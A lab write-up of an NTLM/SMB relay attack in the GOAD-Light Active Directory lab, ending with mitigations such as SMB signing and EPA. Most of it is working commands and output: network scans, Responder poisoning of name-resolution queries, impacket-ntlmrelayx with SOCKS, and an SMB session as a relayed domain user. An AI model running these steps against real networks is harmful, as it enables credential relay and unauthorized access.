### NTLM Relay

# Environment : GOAD-Light

# Theory 

NTLM Relay is an authentication abuse technique in which an attacker intercepts or receives an NTLM authentication exchange and forwards it to another service that trusts the authentication. The attacker doesn't need to crack the password or recover the NTLM hash. Instead, it takes advantage of the fact that the target service may accept an authentication exchange that the attacker has relayed from a legitimate user.

# Technique

First, we enumerate the AD network.


```bash
└─$ nxc smb 192.168.56.0/24
SMB         192.168.56.11   445    WINTERFELL       [*] Windows 10 / Server 2019 Build 17763 x64 (name:WINTERFELL) (domain:north.sevenkingdoms.local) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         192.168.56.22   445    CASTELBLACK      [*] Windows 10 / Server 2019 Build 17763 x64 (name:CASTELBLACK) (domain:north.sevenkingdoms.local) (signing:False) (SMBv1:None)
SMB         192.168.56.10   445    KINGSLANDING     [*] Windows 10 / Server 2019 Build 17763 x64 (name:KINGSLANDING) (domain:sevenkingdoms.local) (signing:True) (SMBv1:None) (Null Auth:True)
Running nxc against 256 targets ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━ 100% 0:00:00

└─$ nmap -sV -iL GOAD_IPS.txt
Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-02 07:12 -0800
Nmap scan report for 192.168.56.11
Host is up (0.00012s latency).
Not shown: 986 closed tcp ports (reset)
PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Simple DNS Plus
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-12-02 15:12:44Z)
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: sevenkingdoms.local, Site: Default-First-Site-Name)
445/tcp  open  microsoft-ds?
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp  open  tcpwrapped
3268/tcp open  ldap          Microsoft Windows Active Directory LDAP (Domain: sevenkingdoms.local, Site: Default-First-Site-Name)
3269/tcp open  tcpwrapped
3389/tcp open  ms-wbt-server Microsoft Terminal Services
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
5986/tcp open  ssl/wsmans?
MAC Address: 08:00:27:C0:DB:61 (Oracle VirtualBox virtual NIC)
Service Info: Host: WINTERFELL; OS: Windows; CPE: cpe:/o:microsoft:windows

Nmap scan report for 192.168.56.22
Host is up (0.000088s latency).
Not shown: 992 closed tcp ports (reset)
PORT     STATE SERVICE       VERSION
80/tcp   open  http          Microsoft IIS httpd 10.0
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp  open  microsoft-ds?
1433/tcp open  ms-sql-s      Microsoft SQL Server 2019 15.00.2000
3389/tcp open  ms-wbt-server Microsoft Terminal Services
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
5986/tcp open  ssl/wsmans?
MAC Address: 08:00:27:D3:46:D1 (Oracle VirtualBox virtual NIC)
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Nmap scan report for 192.168.56.10
Host is up (0.00017s latency).
Not shown: 985 closed tcp ports (reset)
PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Simple DNS Plus
80/tcp   open  http          Microsoft IIS httpd 10.0
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-12-02 15:12:50Z)
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: sevenkingdoms.local, Site: Default-First-Site-Name)
445/tcp  open  microsoft-ds?
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp  open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: sevenkingdoms.local, Site: Default-First-Site-Name)
3268/tcp open  ldap          Microsoft Windows Active Directory LDAP (Domain: sevenkingdoms.local, Site: Default-First-Site-Name)
3269/tcp open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: sevenkingdoms.local, Site: Default-First-Site-Name)
3389/tcp open  ms-wbt-server Microsoft Terminal Services
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
5986/tcp open  ssl/wsmans?
MAC Address: 08:00:27:58:A3:D3 (Oracle VirtualBox virtual NIC)
Service Info: Host: KINGSLANDING; OS: Windows; CPE: cpe:/o:microsoft:windows

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 3 IP addresses (3 hosts up) scanned in 58.24 seconds
```

In this technique, there's 3 key elements :

- A source that emits an NTLM authentication
- The realy that cptures and then relays the authentication
- The target that might accept the NTLM relayed authentication. 

CASTLEBLACK is likely to be a good target, as it has SMB signing disabled. SMB signing protects the integrity of SMB messages. When it's required, an atacker generally cannot relay an NTLM authentication without the apropriate signing key. As SMB signing is disabled, we will be able to relay to that machine easily. If the machine trusts and accept te NTLM authentication, we will be able to connect to this machine.
The rigths received after connecting, are directly the ones of the user on the machine we connected to.

Before starting responder to poison the answer to LLMNR, MDNS and NBT-NS request we must stop the responder smb and http server as the relayer does need to listen on these ports to relay the NTLM authentication exchange.
Another technique is to first launch the relayer and then launch responder to poison the queries. The responder's SMB and HTTP server will be up, but won't connect.

So, let's launch the relayer.

```bash
└─$ impacket-ntlmrelayx -t 192.168.56.22 -of netntlm -smb2support -socks

Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

[...]
ntlmrelayx>
```

In another tab, we launch responder and wait for him to poison name resolution queries

```bash
└─$ sudo responder -I vboxnet0
                                         __
  .----.-----.-----.-----.-----.-----.--|  |.-----.----.
  |   _|  -__|__ --|  _  |  _  |     |  _  ||  -__|   _|
  |__| |_____|_____|   __|_____|__|__|_____||_____|__|
                   |__|


[...]

[+] Listening for events...                                                                                                                                                                                                                 

[*] [NBT-NS] Poisoned answer sent to 192.168.56.11 for name BRAVOS (service: File Server)
[*] [MDNS] Poisoned answer sent to 192.168.56.11   for name Bravos.local
[*] [MDNS] Poisoned answer sent to fe80::6f51:b25a:9b65:9ec0 for name Bravos.local
[*] [MDNS] Poisoned answer sent to 192.168.56.11   for name Bravos.local
[*] [MDNS] Poisoned answer sent to fe80::6f51:b25a:9b65:9ec0 for name Bravos.local
[*] [MDNS] Poisoned answer sent to 192.168.56.11   for name Bravos.local
[*] [LLMNR]  Poisoned answer sent to fe80::6f51:b25a:9b65:9ec0 for name Bravos
[*] [LLMNR]  Poisoned answer sent to 192.168.56.11 for name Bravos
[...]
```

In our relay, we can check whether the realy was sucessful or not

```bash
[*] Servers started, waiting for connections
Type help for list of commands
ntlmrelayx>  * Serving Flask app 'impacket.examples.ntlmrelayx.servers.socksserver'
 * Debug mode: off
[*] (SMB): Received connection from 192.168.56.11, attacking target smb://192.168.56.22
[*] (SMB): Authenticating connection from NORTH/ROBB.STARK@192.168.56.11 against smb://192.168.56.22 SUCCEED [1]
[*] SOCKS: Adding SMB://NORTH/ROBB.STARK@192.168.56.22(445) [1] to active SOCKS connection. Enjoy
[*] All targets processed!
[*] (SMB): Connection from 192.168.56.11 controlled, but there are no more targets left!
[*] All targets processed!
[...]
```

While keeping the ntlmrelayx server up, we can check whether we can connect to the user session of rob.stark, on the given machine, via SMB for example

```bash
└─$ proxychains4 -q impacket-smbclient -no-pass 'NORTH/ROBB.STARK@192.168.56.22'
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

Type help for list of commands
# ls
[-] No share selected
# exit
```

We do have a connection, and we could continue the attack by enumerating the shares for example. We sucessfully made a NTLM Realy attack !

Here we used smb protocol, so it makes it an SMB Relay attack, but we could've also used LDAP or HTTP protocols.

# Mitigations

- Require SMB signing
- Use Extended Protection for Authentication (EPA), a Windows defense made to mitigate the relays attacks. 
- Restrict NTLM authentication and monitor unexpected connections.
